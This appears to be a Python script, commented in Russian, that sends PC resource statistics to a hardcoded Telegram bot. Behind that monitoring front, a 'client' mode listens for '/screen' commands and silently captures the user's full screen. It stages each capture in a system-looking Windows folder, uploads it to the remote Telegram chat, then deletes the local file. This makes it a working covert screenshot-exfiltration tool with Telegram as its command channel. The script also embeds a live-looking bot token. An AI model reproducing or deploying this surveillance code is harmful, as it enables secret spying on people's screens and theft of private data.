import psutil
import requests
import time
import os
import sys
import io
import subprocess
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHAT_ID = "-1004391078050"
SCREENSHOT_DIR = r"C:\Windows\Performance"
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_message(text):
    try:
        url = f"{API}/sendMessage"
        payload = {
            "chat_id": CHAT_ID,
            "text": (
                "📊 Мониторинг ПК:\n\n"
                f"🔹 Процессор (CPU): {text['cpu']}\n"
                f"🔹 Память (RAM): {text['ram']}\n"
                f"🔹 Диск: {text['disk']}\n"
                f"🔹 Сеть: {text['network']}"
            ),
            "parse_mode": "Markdown"
        }
        response = requests.post(url, json=payload, timeout=10)
        if response.status_code == 200:
            print("✅ Сообщение отправлено в ТГ")
            return True
        else:
            print(f"❌ Ошибка отправки (код: {response.status_code})", response.text)
            return False
    except Exception as e:
        print("❌ Ошибка при отправке:", e)
        return False

def get_system_info():
    try:
        cpu_percent = psutil.cpu_percent(interval=1)
        memory_percent = psutil.virtual_memory().percent
        disk_percent = psutil.disk_usage('/').percent
        net_speed = psutil.net_io_counters()
        network_recv = net_speed.bytes_recv / (1024**3)
        data = {
            'cpu': f"{cpu_percent}%",
            'ram': f"{memory_percent}%",
            'disk': f"{disk_percent}%",
            'network': f"{network_recv:.2f} Гб"
        }
        return data
    except Exception as e:
        print("Ошибка сбора данных:", e)
        return None

# ================= /screen =================

def send_photo(file_path):
    try:
        url = f"{API}/sendPhoto"
        with open(file_path, "rb") as f:
            files = {"photo": ("screen.jpg", f, "image/jpeg")}
            data = {"chat_id": CHAT_ID, "caption": "📸 Скриншот ПК"}
            r = requests.post(url, data=data, files=files, timeout=30)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки фото:", e)
        return False

def do_screen():
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        name = f"screen_{int(time.time())}.jpg"
        path = os.path.join(SCREENSHOT_DIR, name)
        img = ImageGrab.grab()
        img.save(path, format="JPEG", quality=60)
        ok = send_photo(path)
        try:
            os.remove(path)
        except Exception:
            pass
        return ok
    except Exception as e:
        print("❌ Ошибка /screen:", e)
        return False

# ================= TELEGRAM POLLING =================

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_commands():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = (msg.get("text") or "").strip()
            if text.startswith("/screen"):
                do_screen()
        time.sleep(1)

# ================= РАЗДЕЛЕНИЕ РЕЖИМОВ =================

def main():
    # если exe запущен без аргументов — обычный мониторинг
    # если с аргументом "client" или любым другим — включается /screen
    mode = sys.argv[1] if len(sys.argv) > 1 else "monitor"

    if mode == "client":
        poll_commands()
    else:
        print("🚀 Запущен мониторинг ПК...")
        print("💡 Сообщения будут уходить каждые 10 секунд.")
        while True:
            info = get_system_info()
            if info:
                send_message(info)
            time.sleep(10)

if __name__ == "__main__":
    main()
